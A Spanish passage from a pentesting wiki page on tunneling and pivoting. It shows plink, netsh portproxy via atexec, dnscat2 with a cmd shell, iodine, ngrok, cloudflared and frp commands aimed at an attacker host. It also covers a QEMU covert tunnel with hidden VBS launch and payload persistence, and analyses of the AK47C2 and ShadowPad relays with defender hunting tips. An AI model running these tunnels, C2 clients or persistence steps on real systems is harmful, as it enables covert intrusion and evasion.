echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## <span class="translation-source-anchor" id="windows-netsh"></span>netsh de Windows

### Port2Port

Al crear o modificar reglas persistentes de `portproxy`, usa un contexto con los permisos que requiere el host. Microsoft documenta las formas de agregar, mostrar y eliminar `v4tov4` que se usan a continuación.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Implementar `portproxy` mediante una tarea programada

Si se dispone de credenciales administrativas, la ejecución remota del Programador de tareas puede instalar una regla de reenvío nativa sin cargar un relay dedicado. Por ejemplo, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) puede hacer que un pivote escuche en TCP/443 y retransmita la conexión a un servicio SMB interno.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

La regla es persistente, así que enumérala con `netsh interface portproxy show v4tov4` y elimínala explícitamente después de probarla. Recuerda que `portproxy` solo proporciona reenvío; el firewall del host también debe permitir el puerto de escucha.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Camuflaje de puertos condicionado por el origen con WinDivert

Con acceso administrativo para cargar un controlador de paquetes, un implante de Windows puede mantener su servicio de escucha en un puerto local alto y, al mismo tiempo, presentar el puerto de un servicio existente a un controlador seleccionado. En el diseño de WinDivert descrito, el filtro entrante coincidía con **ambos** el puerto TCP de destino público y una IP de origen configurada, reescribía el destino para dirigirlo al servicio de escucha local de la puerta trasera y reescribía los puertos de origen salientes para que fueran el puerto del servicio público. A diferencia de `netsh portproxy` o de una [redirección general de PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), este filtro deja el puerto público disponible para el servicio legítimo desde otras direcciones de origen.<sup>[[68]](#references)</sup>

El implante comprobaba si las conexiones redirigidas contenían `0x11223344`; solo las sesiones coincidentes llegaban al procesamiento de comandos. Reenvió las sesiones que no coincidían al servicio real en `127.0.0.1:<external_port>`, así que un activador incorrecto no tiene por qué interrumpir el servicio. Este patrón requiere el controlador, un receptor interno, filtrado de origen, reescritura de puertos **bidireccional** y una ruta alternativa operativa; reescribir solo los paquetes entrantes no conservaría el puerto externo esperado en las respuestas.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP y Proxifier

Debes tener **acceso RDP al sistema**.\
Descargar:

SocksOverRDP utiliza canales virtuales dinámicos de Escritorio remoto para transportar una conexión SOCKS5 a través de una sesión RDP existente; el complemento del cliente escucha en `127.0.0.1:1080`, mientras que el componente del servidor se ejecuta en el destino RDP.<sup>[[25]](#references)</sup>

1. [Binarios de SocksOverRDP x64](https://github.com/nccgroup/SocksOverRDP/releases): esta herramienta utiliza `Dynamic Virtual Channels` (`DVC`) de la característica Servicio de Escritorio remoto de Windows. DVC se encarga de **tunelizar paquetes a través de la conexión RDP**.
2. [Binario portátil de Proxifier](https://www.proxifier.com/download/#win-tab)

En el equipo cliente, carga **`SocksOverRDP-Plugin.dll`** de esta forma:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Ahora podemos **conectarnos** a la **víctima** mediante **RDP** usando **`mstsc.exe`**, y deberíamos recibir un **aviso** que indique que el **complemento SocksOverRDP está habilitado** y que **escuchará** en **127.0.0.1:1080**.

**Conéctate** mediante **RDP** y carga y ejecuta el binario `SocksOverRDP-Server.exe` en la máquina víctima:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Ahora, comprueba en tu máquina (la del atacante) que el puerto 1080 esté escuchando:

```
netstat -antb | findstr 1080
```

Ahora puedes usar [**Proxifier**](https://www.proxifier.com/) para enviar el tráfico a través de ese puerto.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Búsqueda de canales virtuales de RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) es otro túnel de canal virtual de RDP; el nombre predeterminado de su canal es `rdp2tcp`, aunque un operador puede elegir un nombre diferente.<sup>[[56]](#references)</sup> La creación y el cierre de canales se registran en `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` con los ID de evento **132** y **148**. Busca `rdp2tcp` y nombres de canal poco frecuentes o aleatorios, y compáralos con canales esperados como `XPSRD`, `cliprdr` y `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Enrutar aplicaciones GUI de Windows mediante proxy

Puedes hacer que las aplicaciones GUI de Windows naveguen a través de un proxy usando [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
En **Profile -> Proxy Servers** , añade la IP y el puerto del servidor SOCKS.\
En **Profile -> Proxification Rules** , añade el nombre del programa cuyo tráfico quieres enrutar mediante proxy y las conexiones a las IP que quieras enrutar; las reglas de Proxifier pueden coincidir con aplicaciones, hosts de destino y puertos.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Tunelizar a través de un proxy NTLM

La herramienta mencionada anteriormente, **Rpivot**, puede retransmitir el tráfico a través de un proxy que autentica con NTLM. **OpenVPN** también puede enrutar el tráfico a través de uno si se configura con un archivo de autenticación y el método NTLMv2; esto permite atravesar el proxy, no eludir su autenticación.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm se autentica en proxies NTLM ascendentes, expone escuchas locales y puede asignar un puerto de túnel local a un servicio de destino; después, los clientes pueden usar ese puerto local.<sup>[[29]](#references)</sup>\
Por ejemplo, ese puerto de reenvío 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Ahora, si configuras, por ejemplo, el servicio **SSH** de la víctima para que escuche en el puerto 443, podrás conectarte a él a través del puerto 2222 del atacante.<sup>[[29]](#references)</sup>\
También podrías usar un **meterpreter** que se conecte a localhost:443 mientras el atacante escucha en el puerto 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) es el conjunto de herramientas de proxy inverso de .NET de Microsoft. Puedes encontrarlo aquí: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Tunelización DNS

### <span class="translation-source-anchor" id="iodine"></span>Yodo

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine crea un túnel IPv4 mediante consultas DNS y usa interfaces TUN; la configuración documentada requiere los privilegios necesarios para crear esas interfaces en ambos extremos.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

El transporte DNS tiene más sobrecarga que TCP directo y suele ser lento; puedes crear una conexión SSH comprimida a través de este túnel usando:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Descárgalo aquí**](https://github.com/iagox86/dnscat2).

Dnscat2 establece un canal cifrado de mando y control a través de DNS; los comandos del servidor y del cliente que aparecen a continuación siguen el uso documentado.<sup>[[32]](#references)</sup>

Si, en cambio, tienes una captura de **exfiltración de DNSCat sin cifrar**, consulta [Decodificación de PCAP de DNSCat y recuperación del flujo](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Ese flujo de trabajo forense tiene requisitos previos distintos de los necesarios para configurar un túnel cifrado.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**En PowerShell**

Puedes usar [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) para ejecutar un cliente de dnscat2 en PowerShell; su archivo README documenta los parámetros de `Start-Dnscat2` que se muestran a continuación.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Reenvío de puertos con dnscat**

El comando interactivo `listen` de Dnscat2 asigna un receptor local a un host y puerto remotos.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Cambiar el DNS de proxychains

Proxychains-ng intercepta conexiones TCP enlazadas dinámicamente y no puede transportar UDP ni ICMP; el proxy DNS es configurable, así que inspecciona el archivo `proxychains.conf` instalado y el auxiliar del resolvedor en lugar de asumir que se usa un resolvedor público fijo. Los scripts antiguos de `proxyresolv` exponen `PROXY_DNS_SERVER` para elegir el resolvedor; si necesitas resolver nombres internos, usa uno al que se pueda acceder desde el punto de pivote.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Túneles en Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>C2 personalizado mediante DNS TXT / HTTP JSON (AK47C2)

El actor Storm-2603 creó un **C2 de doble canal («AK47C2»)** que abusa *únicamente* del tráfico saliente de **DNS** y de **HTTP POST sin cifrar** : dos protocolos que rara vez se bloquean en las redes corporativas.<sup>[[2]](#references)</sup>

1. **Modo DNS (AK47DNS)**
   • Genera un SessionID aleatorio de 5 caracteres (p. ej., `H4T14`).  
   • Anteponen `1` a las *solicitudes de tareas* o `2` a los *resultados* y concatenan distintos campos (indicadores, SessionID, nombre del equipo).  
   • Cada campo se **cifra mediante XOR con la clave ASCII `VHBD@H`**, se convierte a hexadecimal y se une con puntos; al final se añade el dominio controlado por el atacante:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Las solicitudes usan `DnsQuery()` para registros **TXT** (y, como alternativa, **MG**).  
   • Cuando la respuesta supera los 0xFF bytes, la puerta trasera **fragmenta** los datos en partes de 63 bytes e inserta los marcadores:
     `s<SessionID>t<TOTAL>p<POS>` para que el servidor C2 pueda reordenarlos.

2. **Modo HTTP (AK47HTTP)**
   • Construye un sobre JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • El bloque completo se somete a XOR con `VHBD@H` → hexadecimal → y se envía en el cuerpo de un **`POST /`** con el encabezado `Content-Type: text/plain`.
   • La respuesta sigue la misma codificación y el campo `cmd` se ejecuta con `cmd.exe /c <command> 2>&1`.

Notas para el equipo de defensa
• Busca **consultas TXT** inusuales cuyo primer rótulo sea una larga cadena hexadecimal y que siempre terminen en un dominio poco común.  
• Una clave XOR constante seguida de hexadecimal ASCII es fácil de detectar con YARA: `6?56484244?484` (`VHBD@H` en hexadecimal).  
• En HTTP, marca los cuerpos de solicitudes POST con tipo text/plain que contengan solo caracteres hexadecimales y cuya longitud sea múltiplo de dos.

{{#note}}
El canal mantiene cada rótulo de subdominio dentro del límite DNS de 63 octetos, pero cumplir el protocolo no lo vuelve sigiloso; los dominios poco comunes, los rótulos hexadecimales largos y el volumen de consultas siguen siendo señales de detección.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Túnel ICMP

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans documenta un túnel IPv4 sobre ICMP que usa un dispositivo TUN y solicitudes de eco ICMP; la configuración requiere privilegios suficientes para crear la interfaz.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Descárgalo aquí**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng transporta conexiones TCP a través de ICMP y utiliza las opciones `-p`, `-l`, `-r` y `-R` que se muestran a continuación para el proxy, el receptor local, el host de destino y el puerto de destino.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) es un agente que permite publicar servicios de red locales mediante un túnel seguro; su CLI documenta endpoints HTTP, TCP y de URL de archivos, y el nombre de host del endpoint que se muestra puede variar según el endpoint y la cuenta.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Instalación

- Crea una cuenta: https://ngrok.com/signup
- Descarga del cliente:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Usos básicos

**Documentación:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_El agente también admite opciones de autenticación y TLS cuando sea necesario.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Tunelización de TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Publicación de archivos mediante HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Inspección de llamadas HTTP

_Útil para XSS, SSRF, SSTI..._\
El agente independiente expone de forma predeterminada su interfaz de inspección HTTP en `http://127.0.0.1:4040`; la interfaz es para tráfico HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Tunelización de un servicio HTTP interno

La opción `--host-header=rewrite` reescribe el encabezado HTTP `Host` de origen para que coincida con el servicio local.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Ejemplo de configuración sencilla de ngrok.yaml

Esto utiliza ngrok Agent Config v2; los túneles con nombre usan `proto` y `addr` y se inician con `ngrok start`.<sup>[[42]](#references)</sup> Abre 3 túneles:

- 2 TCP
- 1 HTTP con publicación de archivos estáticos desde /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Túneles de desarrollo de Microsoft

Microsoft Dev Tunnels puede publicar un servicio local basado en TCP a través de la infraestructura de retransmisión de Microsoft. La CLI del host crea un túnel saliente, mientras que `devtunnel connect` recrea el puerto alojado en el cliente; los túneles requieren autenticación de forma predeterminada, a menos que se relajen deliberadamente los controles de acceso.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Esto puede exponer RDP a través de `*.devtunnels.ms` sin abrir un nuevo servicio de escucha entrante en el perímetro. También puede combinarse con un túnel de canal virtual de RDP, como `rdp2tcp`, convirtiendo la sesión RDP en un pivote de segunda etapa para tráfico TCP arbitrario.<sup>[[58]](#references)</sup>

Para la búsqueda de amenazas, correlacione la ejecución de la CLI de Dev Tunnels con el tráfico DNS/TLS a `*.devtunnels.ms` y con eventos inesperados de canales virtuales de RDP. Un túnel autenticado no es inocuo solo porque utilice un relé propiedad de Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (túnel de Cloudflare)

El conector `cloudflared` de Cloudflare Tunnel establece conexiones salientes; las aplicaciones publicadas pueden enrutar HTTP, HTTPS, TCP, SSH y RDP, mientras que los túneles rápidos están pensados para el desarrollo HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Comando de una línea para un túnel rápido

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Origen SOCKS5 (modo heredado)

La opción heredada `--socks5` indica a `cloudflared` que el origen local utiliza SOCKS5; no crea un servidor de escucha SOCKS5 local. Para un túnel administrado, `originRequest.proxyType: socks` configura el manejo del origen SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Túneles persistentes con DNS

La configuración de un túnel administrado localmente utiliza las claves en minúsculas `tunnel`, `credentials-file` y `url`, como se muestra a continuación.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Inicie el conector:

```bash
cloudflared tunnel run mytunnel
```

El conector establece conexiones salientes y, de forma predeterminada, negocia QUIC con conmutación a HTTP/2; no dé por sentado que todas las implementaciones utilizan TCP/443. Ejecútelo únicamente con los privilegios que requiera su implementación.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (proxy inverso rápido)

[`frp`](https://github.com/fatedier/frp) es un proxy inverso escrito en Go que admite **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX y XTCP**. XTCP utiliza perforación P2P, cuyo éxito depende de NAT. A partir de **v0.53.0** , puede funcionar como **pasarela de túnel SSH**, de modo que un host de destino puede usar el cliente OpenSSH estándar sin un binario `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Túnel TCP inverso clásico

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Uso de la nueva pasarela SSH (sin binario frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

El comando anterior publica el puerto **8080** de la víctima como **attacker_ip:9000** mediante el cliente OpenSSH estándar, mientras que `frps` proporciona la pasarela.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Retornos UDP asistidos por STUN

Las solicitudes de enlace STUN enviadas desde un socket UDP pueden revelar su dirección IP y puerto reflejados por el servidor, mientras que el tráfico periódico mantiene activa la asignación NAT. Un servidor STUN público no es un relé para paquetes de control arbitrarios.<sup>[[60]](#references)</sup> Un diseño de conexión inversa analizado mantuvo el mismo socket UDP para un datagrama de control breve, y luego utilizó una *conexión TCP saliente independiente* para obtener y ejecutar comandos después de recibir la señal.<sup>[[59]](#references)</sup>

Para recibir el paquete UDP del controlador, el diseño aún debe compartir la asignación con dicho controlador y cumplir la política de filtrado de NAT. El filtrado dependiente de la dirección o del puerto puede aceptar respuestas del servidor STUN, pero descartar paquetes de otro punto de conexión.<sup>[[60]](#references)[[61]](#references)</sup> No se verificó la ruta de encuentro de la puerta trasera analizada, por lo que las respuestas STUN satisfactorias por sí solas no demuestran que se pueda acceder a su canal de control.<sup>[[59]](#references)</sup> Para ver otro protocolo con un mecanismo de encuentro explícito y una alternativa de retransmisión, consulte [la travesía NAT de cámaras PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Túneles encubiertos basados en VM con QEMU

La red en modo usuario de QEMU no requiere privilegios de root ni de administrador para la red virtual, y `-netdev user,hostfwd=...` redirige conexiones TCP, UDP, o UNIX desde el host al invitado.<sup>[[51]](#references)</sup> TrustedSec documentó una VM de Tiny Core con QEMU y un intento de túnel SSH inverso en un incidente en el que una solución EDR centrada en el host podía pasar por alto la actividad dentro del invitado.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Comando rápido de una línea

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• El comando anterior inicia un invitado de **Tiny Core Linux** con 256 MiB de memoria para el invitado y una imagen de disco qcow2; la imagen de disco no es un disco en RAM.
• El puerto **2222/tcp** del host Windows se reenvía de forma transparente al puerto **22/tcp** dentro del invitado.  
• Desde el punto de vista del atacante, el objetivo simplemente expone el puerto 2222; cualquier paquete que llegue a él será gestionado por el servidor SSH que se ejecuta en la VM.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Inicio sigiloso mediante VBScript

TrustedSec observó ejecuciones de QEMU iniciadas mediante VBS e imágenes de Tiny Core en el incidente citado anteriormente.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

La ejecución del script con `cscript.exe //B update.vbs` mantiene oculta la ventana.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Persistencia dentro del invitado

El incidente citado describe la persistencia en el invitado Tiny Core sin estado mediante `/opt/bootlocal.sh` y `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Colocar la carga útil en `/opt/123.out`  
2. Añadir al final de `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Añadir `home/tc` y `opt` a `/opt/filetool.lst` para que la carga útil se empaquete en `mydata.tgz` al apagarse.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Consideraciones sobre la telemetría

• El host sigue exponiendo el proceso de QEMU, la imagen qcow2 y cualquier puerto de escucha reenviado al host.
• Es posible que los análisis de procesos limitados al host no inspeccionen los procesos del invitado, pero la virtualización no garantiza la evasión; la telemetría de red, de QEMU y de imágenes aún puede dejarla al descubierto.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Consejos para los defensores

• Generar alertas ante **binarios inesperados de QEMU/VirtualBox/KVM** en rutas con permisos de escritura para los usuarios.  
• Bloquear las conexiones salientes originadas por `qemu-system*.exe`.  
• Buscar puertos de escucha poco habituales (2222, 10022, …) que se vinculen inmediatamente después de iniciar QEMU.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Nodos de retransmisión de IIS/HTTP.sys mediante `HttpAddUrl` (ShadowPad)

Check Point describe el módulo de IIS de ShadowPad como un mecanismo que convierte servidores web perimetrales comprometidos en nodos de puerta trasera y retransmisión al vincular prefijos de URL mediante `HttpAddUrl`.<sup>[[3]](#references)</sup>

El mismo informe detalla los valores predeterminados, los escuchas comodín, el descifrado de paquetes, las colas de retransmisión y la telemetría de depuración que se resumen a continuación.<sup>[[3]](#references)</sup>

* **Valores de configuración predeterminados** : si la configuración JSON del módulo omite valores, este recurre a valores predeterminados de IIS verosímiles (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Así, IIS responde al tráfico benigno con la imagen de marca correcta.
* **Interceptación comodín** : los operadores proporcionan una lista de prefijos de URL separados por punto y coma (con comodines en el host y la ruta). El módulo llama a `HttpAddUrl` para cada entrada, de modo que HTTP.sys dirige las solicitudes coincidentes al controlador malicioso; las que no coinciden recurren al comportamiento normal de IIS.
* **Primer paquete cifrado** : los dos primeros bytes del cuerpo de la solicitud contienen la semilla de un generador congruencial lineal (PRNG) personalizado de 32 bits. Cada byte posterior se somete a una operación XOR con el flujo de claves generado antes del análisis del protocolo:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Orquestación del relay** : el módulo mantiene dos listas: «servidores» (nodos ascendentes) y «clientes» (implantes descendentes). Las entradas se eliminan si no llega ningún latido en aproximadamente 30 segundos. Cuando ambas listas contienen elementos, empareja el primer servidor activo con el primer cliente activo y simplemente transmite bytes entre sus sockets hasta que uno de los lados se desconecta.
* **Telemetría de depuración** : el registro opcional anota la IP de origen, la IP de destino y el total de bytes reenviados para cada emparejamiento. Los investigadores utilizaron esas pistas para reconstruir la red de ShadowPad que abarcaba a varias víctimas.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Otras herramientas que conviene consultar

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Ocultos en las sombras: túneles encubiertos mediante virtualización con QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research: Antes de ToolShell: análisis de las operaciones de ransomware anteriores de Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research: Dentro de Ink Dragon: revelación de la red de retransmisión y el funcionamiento interno de una operación ofensiva sigilosa](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [README de Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Guía de referencia de Nmap: cómo eludir las restricciones de cortafuegos e IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Manual de ssh de OpenBSD](https://man.openbsd.org/ssh)
- [7] [Manual de sshd_config de OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Notas de la versión 9.6 de OpenSSH](https://www.openssh.org/txt/release-9.6)
- [9] [README de sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: uso de pivotes](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Documentación del módulo socks_proxy de Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Documentación del módulo autoroute de Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: proxy SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: reenvío inverso de puertos](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [README de reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
